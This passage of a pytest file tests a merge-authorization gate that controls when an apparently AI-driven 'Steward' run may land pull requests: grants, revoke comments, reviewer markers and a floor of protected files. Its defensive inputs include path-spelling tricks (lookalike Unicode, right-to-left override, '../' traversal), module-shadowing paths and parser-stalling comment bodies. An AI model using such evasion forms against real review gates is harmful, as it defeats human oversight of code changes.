"""ADR-0001: the Steward one-shot profile and the two-layer floor.

Every rule is exercised against the SHIPPED policy file, with the refusal it
exists for and the change it is meant to let through. Fixtures only: nothing here
touches GitHub, permissions or the registry. Logins, SHAs and times are synthetic.
"""
from __future__ import annotations

import copy
import json
import subprocess
from pathlib import Path

import pytest
import yaml

from scripts import pr_merge_authorization as gate
from scripts.pr_merge_authorization import (
    WorkflowReader, WorkflowUnreadable, absoluteFloorMatches, buildSnapshot, collapse, contentKey, contentPathsFor,
    evaluate, loadPolicy, pathMatches, profileFloorMatches)

ROOT = Path(__file__).resolve().parents[1]
WORKFLOWS = ROOT / ".github" / "workflows"
HEAD, OLDHEAD, BASE = "a" * 40, "b" * 40, "c" * 40
NOW = "2026-12-23T00:00:00Z"
POLICY = json.loads((ROOT / ".github" / "merge-authorization.json").read_text(encoding="utf-8"))
PROFILE = POLICY["oneShot"]["profiles"]["steward-maintenance"]
RUN = "oneshot-0123456789ab"
GRANT = {"contract": "gaia-oneshot-grant-v1", "repository": "gaia-research/gaia-skill-tree", "runId": RUN,
         "profile": "steward-maintenance", "profileVersion": 1, "baseBranches": ["main"],
         "campaign": "steward-2026-12", "grantedAt": "2026-12-22T00:00:00Z", "expiresAt": "2026-12-29T00:00:00Z"}
TRAILERS = (f"Gaia-OneShot-Profile: steward-maintenance@1\nGaia-OneShot-Grant: #77\n"
            f"Gaia-OneShot-Run: {RUN}\nGaia-OneShot-Executor: executor-1\n")
CODE = ["docs/agents/domain.md", "tests/test_graph.py"]  # one reviewer, nothing a visitor sees
ALLCHECKS = sorted(set(PROFILE["requiredChecks"]) | {n for e in PROFILE["conditionalChecks"] for n in e["checks"]})
PYTHONCHECKS = ["Test, Build, and Smoke Test", "Ruff Multi-Tier Lint Gate",
                "PR guards (vocabulary, taxonomy, version stamp, HTML sinks, licenses)", "Calibration Drift Gate"]


def marker(body, author="founder", at="2026-12-22T02:00:00Z", updated=None):
    return {"id": 9, "author": author, "createdAt": at, "updatedAt": updated or at, "body": body}


def review(reviewer="reviewer-1", verdict="approve", head=HEAD, **kw):
    return marker(f"<!-- gaia-oneshot-review v1 head={head} verdict={verdict} reviewer={reviewer} -->", **kw)


def design(reviewer="designer-1", verdict="none", basis="equivalent", head=HEAD, **kw):
    stated = f" basis={basis}" if basis is not None else ""
    return marker(f"<!-- gaia-oneshot-design v1 head={head} verdict={verdict}{stated} reviewer={reviewer} -->", **kw)


TWO = [review(), review("reviewer-2")]


def run(name, conclusion="success", status="completed", at="1", app=15368):
    return {"name": name, "headSha": HEAD, "status": status, "conclusion": conclusion, "startedAt": at, "appId": app}


def snapshot(files=None, comments=None, checks=None, statuses=None, contents=None, previous=(), **overrides):
    files = list(CODE if files is None else files)
    snap = {
        "pullRequest": {"state": "open", "isDraft": False, "headSha": HEAD, "baseSha": BASE,
                        "headRepo": "gaia-research/gaia-skill-tree", "baseRepo": "gaia-research/gaia-skill-tree",
                        "baseRef": "main", "changedFiles": len(files), "body": TRAILERS,
                        "headRef": "dev/steward-oneshot-77", "author": "founder"},
        "files": files, "previousFiles": list(previous), "filePatches": {},
        "fileStatuses": {**{f: "modified" for f in files}, **(statuses or {})},
        "fileContents": contents or {},
        "diffRange": {"baseSha": BASE, "headSha": HEAD},
        "recheck": {"headSha": HEAD, "baseSha": BASE, "baseRef": "main"},
        "baseRules": [{"type": "required_status_checks"}],
        "grantIssue": {
            "number": 77, "state": "open", "labels": ["oneshot:authorized"],
            "comments": [marker("```gaia-oneshot-grant\n" + json.dumps(GRANT) + "\n```", at="2026-12-22T00:01:00Z")],
            "labelEvents": [{"event": "labeled", "label": "oneshot:authorized", "actor": "founder",
                             "createdAt": "2026-12-22T00:02:00Z"}]},
        "prComments": [review()] if comments is None else comments,
        "checkRuns": [run(n) for n in ALLCHECKS] if checks is None else checks,
        "permissions": {"founder": "admin", "outsider": "read", "writer": "write"},
    }
    snap["pullRequest"].update(overrides.pop("pullRequest", {}))
    snap.update(overrides)
    return snap


def decide(snap, policy=POLICY, final=True, **kw):
    return evaluate(snap, policy, now=NOW, final=final, **kw)


def variant(**changes):
    policy = copy.deepcopy(POLICY)
    profile = policy["oneShot"]["profiles"]["steward-maintenance"]
    for key, value in changes.items():
        if value is None:
            profile.pop(key)
        else:
            profile[key] = value
    return policy


def allows(decision):
    assert decision.authorized, decision.reasons
    assert decision.route == "one-shot"
    return decision.receipt


def refuses(decision, fragment):
    assert not decision.authorized, decision.toJson()
    assert any(fragment in reason for reason in decision.reasons), decision.reasons


# --- the shipped profile lets ordinary maintenance through -----------------------

def testEngineeringRepairLandsWithReceipt():
    receipt = allows(decide(snapshot()))
    assert receipt["profile"] == "steward-maintenance" and receipt["runId"] == RUN and receipt["grantIssue"] == 77
    assert receipt["reviewers"] == ["reviewer-1"] and receipt["reviewer"] == "reviewer-1"
    assert receipt["design"] is None and receipt["guardPaths"] == []
    assert set(receipt["conditionalChecks"]) == set(PYTHONCHECKS[:3])


@pytest.mark.parametrize("files", [
    [".agents/skills/fuse/SKILL.md", ".claude/skills/fuse/SKILL.md"],
    ["docs/agents/domain.md", "docs/architecture/world-tree-model.md", "docs/en/NOTES.md", "DEV.md", "CHANGELOG.md"],
    ["founder/reports/steward-2026-12/RUN.md", "founder/MEMORY.md"],
    ["docs/graph/gaia.json", "docs/graph/gaia.gexf", "docs/api/v1/leaderboard.json", "docs/tree.md", "docs/sitemap.xml",
     "registry/registry.md", "skill-trees/mattpocock/skill-tree.md"],
    ["docs/meta/2026-12-SWEEP.md", "docs/meta/posts.json"],
    ["tests/test_graph.py", "tests/fixtures/graph.json"],
])
def testRepresentativeStewardDiffsLandWithOneReview(files):
    allows(decide(snapshot(files=files)))


def testARealisticLandingNeedsTwoReviewersAndAnAttestation():
    files = ["src/gaia_cli/graph.py", "scripts/build_docs.py", "docs/u/mattpocock/index.html", "docs/graph/gaia.svg",
             "tests/steward/test_sensors.py", "founder/reports/steward-2026-12/FOUNDER-CHOICES.md"]
    receipt = allows(decide(snapshot(files=files, comments=[*TWO, design(basis="generated,equivalent")])))
    assert receipt["guardPaths"] == [files[5], files[1], files[0], files[4]]
    assert receipt["frontendPaths"] == [files[3], files[2], files[1], files[0]]
    refuses(decide(snapshot(files=files, comments=TWO)), "no design attestation")
    refuses(decide(snapshot(files=files, comments=[review(), design()])), "only 1 of 2")


def testBranchesAreTheGrantsOwn():
    allows(decide(snapshot(pullRequest={"headRef": "dev/steward-oneshot-77-ci"})))
    for head in ("dev/steward-oneshot-78", "dev/steward-oneshot-778", "dev/steward-integration", "dev/oneshot-77",
                 "dev/steward-oneshot-77/ci"):
        refuses(decide(snapshot(pullRequest={"headRef": head})), "not a branch of grant issue #77")


def testKillSwitchAndProfileRemovalStopTheRoute():
    policy = copy.deepcopy(POLICY)
    policy["oneShot"]["enabled"] = False
    refuses(decide(snapshot(), policy=policy), "switched off")
    policy = copy.deepcopy(POLICY)
    del policy["oneShot"]["profiles"]["steward-maintenance"]
    refuses(decide(snapshot(), policy=policy), "not on the one-shot allowlist")


def testClosingTheTrackingIssueEndsTheGrant():
    for state in ("closed", None, "OPEN"):
        snap = snapshot()
        snap["grantIssue"]["state"] = state
        refuses(decide(snap), "grant issue is not open")


def testAClosedIntakeIssueEndsACurationGrantToo():
    from tests.test_oneshot_merge_gate import decide as curationDecide, snapshot as curationSnapshot
    snap = curationSnapshot()
    snap["grantIssue"]["state"] = "closed"
    refuses(curationDecide(snap), "grant issue is not open")


@pytest.mark.parametrize("body", [
    "gaia-oneshot-revoke", "gaia-oneshot-revoke\r\nstop now", "Stopping this.\r\ngaia-oneshot-revoke\r\n",
    "Stop.\rgaia-oneshot-revoke\r", "`gaia-oneshot-revoke`", f"  `gaia-oneshot-revoke {RUN}`\r\n",
    f"gaia-oneshot-revoke {RUN}", "```\r\ngaia-oneshot-revoke\r\n```", f"gaia-oneshot-revoke `{RUN}`",
    "**gaia-oneshot-revoke**", "gaia-oneshot-revoke.", "Gaia-Oneshot-Revoke", "gaia-oneshot-revoke #77",
    "gaia-oneshot-revoke please stop", "- gaia-oneshot-revoke", "* __gaia-oneshot-revoke__!", "> gaia-oneshot-revoke",
    "/gaia-oneshot-revoke", "<!-- gaia-oneshot-revoke -->", "<b>gaia-oneshot-revoke</b>",
    '<p class="x"><b>gaia-oneshot-revoke</b></p>', "\U0001f6d1 gaia-oneshot-revoke", "! gaia-oneshot-revoke", "- [x] gaia-oneshot-revoke",
    "1. gaia-oneshot-revoke", "- [ ] gaia-oneshot-revoke", "\"gaia-oneshot-revoke\"", "\u200bgaia-oneshot-revoke",
    f"gaia-oneshot-revoke oneshot-ffffffffffff and {RUN.upper()}", "Stop.\u2028gaia-oneshot-revoke"])
def testRevokeCommentIsReadAsPeopleTypeIt(body):
    snap = snapshot()
    snap["grantIssue"]["comments"].append(marker(body))
    refuses(decide(snap), "admin revoke marker")


@pytest.mark.parametrize("body", [
    "To stop this, comment `gaia-oneshot-revoke`.", "gaia-oneshot-revoke oneshot-ffffffffffff", "see gaia-oneshot-revoke",
    "<b>Never</b> gaia-oneshot-revoke", "\u00e9 gaia-oneshot-revoke",
    "- gaia-oneshot-revoke `oneshot-ffffffffffff`.", "gaia-oneshot-revoked last week", "gaia-oneshot-revoke-later"])
def testMentioningTheRevokeMarkerDoesNotRevoke(body):
    snap = snapshot()
    snap["grantIssue"]["comments"].append(marker(body))
    allows(decide(snap))


def testOnlyAnAdminRevokes():
    snap = snapshot()
    snap["grantIssue"]["comments"].append(marker("gaia-oneshot-revoke", author="writer"))
    allows(decide(snap))


def hostileLines(units, tail=""):
    limit = gate.MAXCOMMENTCHARS - len(tail)
    return ["".join([u * (limit // len(u)), tail]) for u in units]


REVOKEUNITS = ["0)", "[x]", "<a ", "<!--", "[", "1", "<b>", "</b", "- ", "[ ]", "0)[x]<a <!--", "<a 0)>", "<x " + " " * 50, "*_~`"]
MARKERUNITS = ["<!-- ", "<!--", "gaia-oneshot-review v1 ", "<!-- gaia-oneshot-review v1 ", "gaia-oneshot-design v1 head=",
               f"<!-- gaia-oneshot-review v1 head={HEAD} verdict=approve reviewer=a", "head = ", " ", "\n", "a" * 39 + " ",
               f"<!-- gaia-oneshot-design v1 head={HEAD} verdict=none basis=a "]
GRANTUNITS = ["```gaia-oneshot-grant\n", "```gaia-oneshot-grant", "```gaia-oneshot-grant\n\n", "\n", "\n```", "[", "{\"a\":"]


def testHostileCommentsAreReadInLinearTime():
    """Anyone can comment on a public issue; none of it may stall the gate."""
    import time
    grantStart = "```gaia-oneshot-grant"
    started = time.monotonic()
    for line in hostileLines(REVOKEUNITS) + hostileLines(REVOKEUNITS, "gaia-oneshot-revoke-x"):
        assert not gate.revokes(line, RUN)
    for unit in REVOKEUNITS[:4]:
        assert not gate.revokes(unit * 50000, RUN)
    assert gate.revokes(hostileLines(["0)[x]"], "gaia-oneshot-revoke")[0], RUN)
    for body in hostileLines(MARKERUNITS):
        snap = snapshot(comments=[marker(body)])
        for pattern, kind in ((gate.REVIEWMARKER, "review"), (gate.DESIGNMARKER, "design")):
            gate.markersFor(snap, HEAD, pattern, "founder", kind)
    for body in hostileLines(GRANTUNITS) + [grantStart + b for b in hostileLines(GRANTUNITS, grantStart)]:
        gate.grantText(body)
    for body in hostileLines(["Gaia-OneShot-Run: ", "Gaia-OneShot-Run: x ", " ", "Gaia-OneShot-Run: x\n", "x\t"], "y"):
        gate.parseTrailers("Gaia-OneShot-Run: " + body)
    assert time.monotonic() - started < 10


def testHostileGrantCommentsDoNotStopTheRealOne():
    snap = snapshot()
    fence = "```gaia-oneshot-grant\n%s\n```"
    snap["grantIssue"]["comments"] += [marker(fence % ("[" * 60000), author="outsider"), marker(fence % "\n" * 2000, author="outsider")]
    allows(decide(snap))


def testAnOverlongCommentRefuses():
    long = marker("x" * (gate.MAXCOMMENTCHARS + 1))
    refuses(decide(snapshot(comments=[review(), long])), "longer than GitHub allows")
    snap = snapshot()
    snap["grantIssue"]["comments"].append(long)
    refuses(decide(snap), "longer than GitHub allows")


def testHostileFilesAreReadInLinearTime():
    import time
    started = time.monotonic()
    size = 400_000
    for unit in ("<!-- gaia:a-start -->", "<!-- gaia:a-start-start", "<!-- gaia:a-end -->", "<!-- gaia:a-start --><!-- gaia:b-end -->",
                 "<!-- gaia:" + "a-start-" * 50):
        gate.outsideRegions(unit * (size // len(unit)))
    gate.outsideRegions("".join(f"<!-- gaia:n{i}-start -->" for i in range(size // 25)))
    for line in (">" * (size // 2) + "<" * (size // 2), "<" * (size // 2) + ">" * (size // 2), "1," * (size // 2) + "x",
                 "1" * size + "x", '<meta name="description" content="' * (size // 34)):
        gate.normalizeNumeric(line, True)
        gate.normalizeNumeric(line)
    for text in ("".join(f"k{i}: v\n" for i in range(size // 9)), "a: '" + "''" * (size // 2), "a: [" + "b, " * (size // 3),
                 "a: |\n" + "  x\n" * (size // 4), "a: >" + " " * size + "x", "a: '" + " " * size + "x", "a: b" + " #" * (size // 2),
                 "".join(" " * i + "a:\n" for i in range(800)), "".join(" " * (2 * i) + "- a:\n" for i in range(400)),
                 "a:\n" + "  - b\n" * (size // 6), "a" * size + ": x", "a: github" + " " * size + "x\n"):
        try:
            gate.privilegeFacts(WorkflowReader(text).read())
        except WorkflowUnreadable:
            pass
    assert time.monotonic() - started < 15


def testCrlfBodiesReadLikeAnyOther():
    allows(decide(snapshot(pullRequest={"body": "Landing.\r\n\r\n" + TRAILERS.replace("\n", "\r\n")})))
    doubled = TRAILERS.replace("\n", "\r\n") + "Gaia-OneShot-Run: oneshot-ffffffffffff\n"
    refuses(decide(snapshot(pullRequest={"body": doubled})), "more than once")


REVIEWTEXT = f"<!-- gaia-oneshot-review v1 head={HEAD} "


@pytest.mark.parametrize("body", [
    REVIEWTEXT + "verdict=reject reviewer=rev-b -->", REVIEWTEXT + "verdict=Changes reviewer=rev-b -->",
    REVIEWTEXT + "verdict=changes reviewer=rev b -->", REVIEWTEXT + "verdict=changes reviewer=rev-b reason=x -->",
    REVIEWTEXT + "verdict=changes", REVIEWTEXT.upper() + "VERDICT=CHANGES REVIEWER=B -->",
    f"<!-- gaia-oneshot-review v2 head={HEAD} verdict=changes reviewer=b -->",
    f"<!-- gaia-oneshot-review head: {HEAD[:9]}, verdict: changes -->",
    f"<!--\r\ngaia-oneshot-review v1\r\nhead = {HEAD}\r\nverdict=changes reviewer=b -->",
    f"<!-- gaia-oneshot-design v1 head={HEAD} verdict=design basis=new layout reviewer=d2 -->",
    f"<!-- gaia-oneshot-design v1 head={HEAD} verdict=Design reviewer=d2 -->",
    f"gaia-oneshot-review v1 head={HEAD} verdict=changes reviewer=b", f"`gaia-oneshot-review v1 by b, head = {HEAD[:8]}`",
    "<!-- gaia-oneshot-review v1 verdict=changes reviewer=b -->", f"<!-- gaia-oneshot-review: changes --> {HEAD}",
    f"<!-- gaia-oneshot-review v1 head={HEAD[:6]} verdict=changes reviewer=b -->",
    f"&lt;!-- gaia-oneshot-review v1 head={HEAD} verdict=changes --&gt;",
])
def testAnUnreadableMarkerForThisHeadBlocksUntilItIsDeleted(body):
    bad = marker(body, at="2026-12-22T03:00:00Z")
    good = [review(), design()]
    decision = decide(snapshot(files=["docs/js/atlas-core.js"], comments=[*good, bad]))
    refuses(decision, "unreadable")
    refuses(decision, "delete that comment")
    later = [review(at="2026-12-22T04:00:00Z"), design(at="2026-12-22T04:00:00Z")]
    refuses(decide(snapshot(files=["docs/js/atlas-core.js"], comments=[*good, bad, *later])), "unreadable")
    outsider = {**bad, "author": "outsider"}
    allows(decide(snapshot(files=["docs/js/atlas-core.js"], comments=[*good, outsider])))


@pytest.mark.parametrize("body", [
    "Please post a gaia-oneshot-review marker once CI is green.", "`gaia-oneshot-design` is still missing.",
    f"Reviewed {HEAD}, all good.", f"<!-- gaia-oneshot-review v1 head={OLDHEAD} verdict=reject reviewer=b -->",
    f"The gaia-oneshot-review marker is above. --> The head is {HEAD}.",
    f"I will post the gaia-oneshot-review marker for {HEAD[:7]} later.", f"gaia-oneshot-design for {HEAD}: coming",
])
def testProseAboutMarkersDoesNotBlock(body):
    allows(decide(snapshot(comments=[review(), marker(body)])))


def testAnUnreadableReviewMarkerBlocksCurationToo():
    from tests.test_oneshot_merge_gate import decide as curationDecide, review as curationReview, snapshot as curationSnapshot
    bad = marker(REVIEWTEXT + "verdict=reject reviewer=rev-b -->")
    refuses(curationDecide(curationSnapshot(prComments=[curationReview(), bad])), "unreadable review marker")


def testMixedDiffTakesTheStrictestGate():
    refuses(decide(snapshot(files=CODE + ["packages/cli-npm/cli/index.js"])), "one-shot floor")
    refuses(decide(snapshot(files=CODE + ["registry/nodes/basic/pixel-art.json"])), "outside profile")


# --- absolute floor ----------------------------------------------------------------

ABSOLUTE = [
    ".github/merge-authorization.json", ".github/actions/setup/action.yml", ".github/CODEOWNERS", "CODEOWNERS",
    "docs/CODEOWNERS", ".github/workflows/steward-build-claude.lock.yml", ".github/workflows/steward-build-claude.md",
    ".github/workflows/new.yaml", ".github/aw/actions-lock.json",
    "scripts/pr_merge_authorization.py", "tests/test_pr_merge_authorization.py", "tests/test_oneshot_merge_gate.py",
    "tests/test_steward_oneshot_gate.py", "tests/test_steward_oneshot_land.py", "tests/test_auto_merge_workflow.py",
    "tests/test_oneshot_ledger.py", "src/gaia_cli/oneshot.py", "src/gaia_cli/commands/dev/oneshotCmd.py",
    "founder/steward/POLICY.yaml", "founder/steward/decisions/x.json", "founder/steward/pr-producers.json",
    "src/gaia_cli/steward/policy.py", "src/gaia_cli/steward/calibrationroute.py",
    "src/gaia_cli/steward/issuehygiene/hygienepolicy.py", "src/gaia_cli/steward/issuehygiene/authority.py",
    "src/gaia_cli/steward/prmaintenance/policy.py", "src/gaia_cli/steward/prmaintenance/producers.py",
    "src/gaia_cli/steward/prmaintenance/gate.py",
    "founder/STEWARD.md", "founder/ONESHOT_RATIFICATION_2026-12-20.md", "founder/ENDGAME - SCHEMA.md",
    "docs/adr/0001-steward-one-shot.md", "CLAUDE.md", "AGENTS.md", "GEMINI.md", "META.md", "src/gaia_cli/AGENTS.md",
    "src/gaia_cli/steward/CLAUDE.md", "scripts/GEMINI.md", ".agents/skills/x/AGENTS.md", "tests/CLAUDE.md",
    "GOVERNANCE.md", "CONTEXT.md", "SECURITY.md", "CONTRIBUTING.md", "LICENSE", "PATENTS.md", "PRIVACY.md", "PRODUCT.md",
    "registry/schema/meta.json", "docs/schema/meta.json", "src/gaia_cli/data/registry/schema/run.py",
    "src/gaia_cli/data/registry/schema/CLAUDE.md", "src/gaia_cli/data/registry/benchmark-sources.json",
    "src/gaia_cli/data/curation/principles.json", "src/gaia_cli/data/new/x.json",
    "src/gaia_cli/data/trust/sigstore-trusted-root.jsonl",
    "src/gaia_cli/trustMagnitude.py", "src/gaia_cli/grading.py", "src/gaia_cli/taxonomy.py", "src/gaia_cli/origin.py",
    "src/gaia_cli/frozen.py", "src/gaia_cli/authz.py", "src/gaia_cli/evidence.py", "src/gaia_cli/promotion.py",
    "src/gaia_cli/curation/authorization.py", "src/gaia_cli/benchmarkCatalog.py", "src/gaia_cli/structuralGraph.py",
    "src/gaia_cli/suiteMembership.py", "src/gaia_cli/registryMaps.py", "src/gaia_cli/redaction.py",
    "scripts/generateNamedIndex.py", "src/gaia_cli/versioning.py", "tests/test_validate.py", "scripts/sync_bundled_schemas.py",
    "src/gaia_cli/steward/campaigns.py", "src/gaia_cli/steward/prmaintenance/executor.py",
    "src/gaia_cli/steward/prmaintenance/coordination.py", "src/gaia_cli/steward/prmaintenance/cli.py",
    "src/gaia_cli/steward/issuehygiene/executor.py", "src/gaia_cli/steward/issuehygiene/closure.py",
    "src/gaia_cli/steward/issuehygiene/questions.py", "src/gaia_cli/steward/issuehygiene/pilotledger.py",
    "src/gaia_cli/steward/issuehygiene/reconcile.py", "src/gaia_cli/steward/decisionrecords.py",
    "src/gaia_cli/steward/prmaintenance/evaluate.py",
    "scripts/gaia_cli/__init__.py", "scripts/gaia_cli/trustMagnitude.py", "scripts/gaia_cli.py",
    "tests/gaia_cli/__init__.py", "tests/upstream/gaia_cli/x/y.py", "tests/upstream/gaia_cli.py",
    ".agents/skills/x/CLAUDE.local.md", "src/gaia_cli/AGENTS.override.md", ".claude/settings.json", ".claude/agents/a.md",
    ".agents/skills/x/.claude/settings.json", ".agents/plugins/p.json", "scripts/.codex/config.toml",
    # what Python would import instead of a floored module, and compiled files anywhere
    "src/gaia_cli/trustMagnitude/__init__.py", "src/gaia_cli/authz/__init__.py", "src/gaia_cli/oneshot/__init__.py",
    "src/gaia_cli/steward/policy/__init__.py", "src/gaia_cli/commands/dev/oneshotCmd/__init__.py",
    "src/gaia_cli/trustMagnitude.abi3.so", "src/gaia_cli/grading/__init__.pyc", "src/gaia_cli/origin.pyi",
    "src/gaia_cli/trustMagnitude/deep/data.txt", "scripts/pr_merge_authorization/__init__.py", "scripts/generateNamedIndex.pyc",
    "scripts/yaml/__init__.pyc", "scripts/yaml/__init__.abi3.so", "tests/yaml/__init__.pyc", "scripts/json.so",
    "src/gaia_cli/x.pyd", "src/gaia_cli/__pycache__/registry.cpython-312.pyc", "scripts/a.pth", "scripts/sitecustomize.py",
    "pyproject.toml", "uv.lock", "package.json", "scripts/steward-browser/package-lock.json", "wrangler.toml",
    "worker/index.js", "workers/x.js", ".githooks/pre-commit", ".mcp.json", "scripts/compress-assets.requirements.txt",
    "tests/pytest.ini", "tests/ruff.toml", "scripts/.gitattributes",
    "docs/css/tokens.css", ".agents/skills/x/a.css", "docs/og/a.json", "docs/assets/readme.txt",
    "docs/badges/registry.json", "docs/badges/_assets/a/b.svg", "docs/meta/reports/tree.svg", "founder/reports/shot.png",
    "tests/fixtures/x.woff2", "DESIGN.md", "docs/js/mounts.js", "docs/js/site-nav.js",
]


@pytest.mark.parametrize("path", ABSOLUTE)
def testAbsoluteFloorRefusesEvenWhenThePolicyListsEverything(path):
    everything = ["**"]
    policy = variant(paths=everything, floorExceptions=everything, workflowPaths=everything, frontendPaths=everything)
    snap = snapshot(files=CODE + [path], comments=[review(), review("reviewer-2"), design()])
    refuses(decide(snap, policy=policy), "absolute floor")
    refuses(decide(snap), "one-shot floor")


@pytest.mark.parametrize("path", [
    "claude.MD", "Founder/Steward/policy.yaml", "docs/JS/Site-Nav.js", "SRC/gaia_cli/authz.py", "docs/x.CSS", "docs/x.PnG",
    "ＣＬＡＵＤＥ.md", "scripts/pr_merge_authorization.ｐｙ", "founder/steward/POLICY\u200b.yaml",
    "docs/adr/a\nb.md", "scripts/../CLAUDE.md", "./CLAUDE.md", "/CLAUDE.md", "scripts\\pr_merge_authorization.py",
    "scripts//x.py", "scripts/x.py ", "scripts/\u202egpj.py", "scripts/./x.py",
])
def testAbsoluteFloorCatchesSpellingTricks(path):
    assert absoluteFloorMatches(path)
    refuses(decide(snapshot(files=CODE + [path]), policy=variant(paths=["**"], floorExceptions=["**"])), "absolute floor")


def testRenamingAFileOffTheAbsoluteFloorRefuses():
    snap = snapshot(files=["scripts/gate_old.py"], previous=["scripts/pr_merge_authorization.py"],
                    statuses={"scripts/gate_old.py": "renamed"})
    refuses(decide(snap), "absolute floor")


def testAbsoluteFloorExceptionsArePinned():
    assert gate.ABSOLUTEFLOOREXCEPTIONS == (
        "founder/MEMORY.md", "docs/graph/gaia.svg", "docs/badges/index.html", "src/gaia_cli/CLAUDE.md",
        "src/gaia_cli/GEMINI.md", "src/gaia_cli/data/registry/schema/**/*.json")
    for odd in ("founder/memory.md", "src/gaia_cli/claude.md", "src/gaia_cli/data/registry/Schema/meta.json"):
        assert absoluteFloorMatches(odd), "an odd spelling is not the excepted file"


MIRROR = "src/gaia_cli/data/registry/schema/meta.json"


@pytest.mark.parametrize("path", [
    MIRROR, "src/gaia_cli/data/registry/schema/evidence/benchmark-result.schema.json",
    "src/gaia_cli/CLAUDE.md", "src/gaia_cli/GEMINI.md"])
def testSchemaMirrorAndDeveloperReferencesLandWithTwoReviewers(path):  # and see testMirrorMayOnlyBeModified
    refuses(decide(snapshot(files=[path])), "only 1 of 2")
    receipt = allows(decide(snapshot(files=[path], comments=[review(), review("reviewer-2")])))
    assert receipt["guardPaths"] == [path]
    assert "Test, Build, and Smoke Test" in receipt["conditionalChecks"]  # the job that proves mirror parity
    curation = copy.deepcopy(POLICY)
    curation["oneShot"]["profiles"]["curation-full-pipeline"]["paths"].append("src/**")
    oneShot = loadPolicy(curation)[0]["oneShot"]
    assert profileFloorMatches(path, oneShot, oneShot["profiles"]["curation-full-pipeline"])


@pytest.mark.parametrize("canonical", ["registry/schema/meta.json", "docs/schema/meta.json"])
def testMirrorTogetherWithACanonicalSchemaRefuses(canonical):
    refuses(decide(snapshot(files=[MIRROR, canonical], comments=[review(), review("reviewer-2")])), "absolute floor")


def testUnattendedRouteCannotLandTheGatesOwnTests():
    for path in ("tests/test_steward_oneshot_gate.py", "tests/test_oneshot_merge_gate.py"):
        decision = decide(snapshot(files=[path], pullRequest={"body": "no trailers"}))
        refuses(decision, "absolute floor")
    assert decide(snapshot(files=["tests/test_graph.py"], pullRequest={"body": "none"})).route == "unattended"


@pytest.mark.parametrize("path", [
    "tests/steward/test_models_policy.py", "tests/steward/issuehygiene/test_d1_policy.py", "tests/test_authz.py",
    "tests/test_curation_authorization.py", "tests/test_grading.py", "tests/test_origin_rule.py", "tests/test_frozen_skills.py",
    "tests/test_meta_guard.py", "tests/test_trust_magnitude.py", "tests/TEST_AUTHZ.py", "tests/conftest.py", "tests/helpers.py"])
def testUnattendedRouteRefusesTheTestsThatJudgeAuthority(path):
    refuses(decide(snapshot(files=[path], pullRequest={"body": "no trailers"})), "tests that need independent review")


def testDeclaringTheOneShotRouteLeavesTheUnattendedOne():
    """A tests-only diff would land unattended; once it names a run, that run's rules decide."""
    files = ["tests/test_graph.py"]
    assert allows(decide(snapshot(files=files)))["reviewers"] == ["reviewer-1"]
    refuses(decide(snapshot(files=files, comments=[review(verdict="changes")])), "requests changes")
    refuses(decide(snapshot(files=files, comments=[review(), design(verdict="design")])), "design decision")
    refuses(decide(snapshot(files=files, comments=[])), "stale or missing review")
    revoked = snapshot(files=files)
    revoked["grantIssue"]["labels"].append("oneshot:revoked")
    refuses(decide(revoked), "revoke label")
    refuses(decide(snapshot(files=files, pullRequest={"body": "Gaia-OneShot-Run: x\n"})), "trailers missing")


def testTrackedFilesCurationProfilesListAreNeverOnTheAbsoluteFloor():
    """The new layer changes nothing for the profiles of 2026-12-20."""
    tracked = subprocess.run(["git", "ls-files", "-z"], cwd=ROOT, capture_output=True, text=True, check=True).stdout
    policy, problems = loadPolicy(POLICY)
    assert problems == []
    for name in ("curation-full-pipeline", "generated-artifact-sync"):
        profile = policy["oneShot"]["profiles"][name]
        assert not profile["hasControls"] and not profile["floorExceptions"]
        for path in filter(None, tracked.split("\0")):
            if pathMatches(path, profile["paths"]):
                assert profileFloorMatches(path, policy["oneShot"], profile) == gate.floorMatches(
                    path, policy["oneShot"]["floorPaths"]), path
                assert not absoluteFloorMatches(path), path


def testEveryFlooredModuleHasItsShadowFormsFloored():
    for pattern in gate.ABSOLUTEFLOOR:
        if pattern.endswith(".py") and "*" not in pattern:
            stem = pattern[:-3]
            for form in (f"{stem}/__init__.py", f"{stem}/x/y.txt", f"{stem}.cpython-312-x86_64-linux-gnu.so", f"{stem}.pyi",
                         f"{stem.upper()}/__init__.py"):
                assert absoluteFloorMatches(form), form


def importsOf(path):
    """Repository files a module imports, by static reading."""
    import ast
    source = ROOT / path
    package = list(Path(path).with_suffix("").parts[1:-1]) if path.startswith("src/") else []
    names = set()
    for node in ast.walk(ast.parse(source.read_text(encoding="utf-8"))):
        if isinstance(node, ast.Import):
            names.update(alias.name for alias in node.names)
        elif isinstance(node, ast.ImportFrom):
            above = package[:len(package) - node.level + 1] if node.level else []
            module = ".".join([*above, *([node.module] if node.module else [])])
            names.update([module, *(f"{module}.{alias.name}" for alias in node.names)])
    found = set()
    for name in filter(None, names):
        parts = name.split(".")
        for base in ("src", "scripts"):
            for candidate in (Path(base, *parts).with_suffix(".py"), Path(base, *parts, "__init__.py")):
                if (ROOT / candidate).is_file():
                    found.add(candidate.as_posix())
    return found


# What floored modules import without being floored. Each was read; two reviewers
# judge a change to it. A new import must be floored or added here with its reason.
REVIEWEDASSAFE = {
    "__init__.py": "console encoding only",
    "frontmatter.py": "parses text; decides nothing about it",
    "registry.py": "path helpers",
    "scanner.py": "reads the local config that names the user; authz.py decides what that user may do",
    "curation/assessment.py": "builds the receipt that curation/authorization.py judges",
    "curation/freshness.py": "hashes compared by curation/authorization.py",
    "curation/reconciliation.py": "compares catalogues; grants nothing",
    "steward/__init__.py": "package marker",
    "steward/clock.py": "real clock with a test seam",
    "steward/lane.py": "state machine; its limits are bounded by steward/policy.py",
    "steward/custody.py": "append-only git store; git refuses a stale writer and pilotledger.py checks what it reads",
    "steward/ledger.py": "compare-and-swap store; the executors re-check what they read from it",
    "steward/mirrors.py": "lists the two mirrors; steward/policy.py pins the writable paths",
    "steward/models.py": "data shapes",
    "steward/primitives/redact.py": "removes secrets from text",
    "steward/sensors.py": "observes; a finding authorizes nothing by itself",
    "steward/issuehygiene/census.py": "reads and validates the snapshot; reconcile.py decides what it proves",
    "steward/issuehygiene/identity.py": "names an issue from its text; reconcile.py demands the proof",
    "steward/issuehygiene/registryindex.py": "reads registry records",
    "steward/issuehygiene/sensor.py": "file names and debt rendering; never consulted for authority",
    "steward/issuehygiene/outcomes.py": "local memory of finished closures; the published pilot ledger and the budget are the limits",
    "steward/prmaintenance/__init__.py": "package marker",
    "steward/prmaintenance/census.py": "reads and validates the snapshot",
    "steward/prmaintenance/collect.py": "GET requests only; gate.py judges the answer",
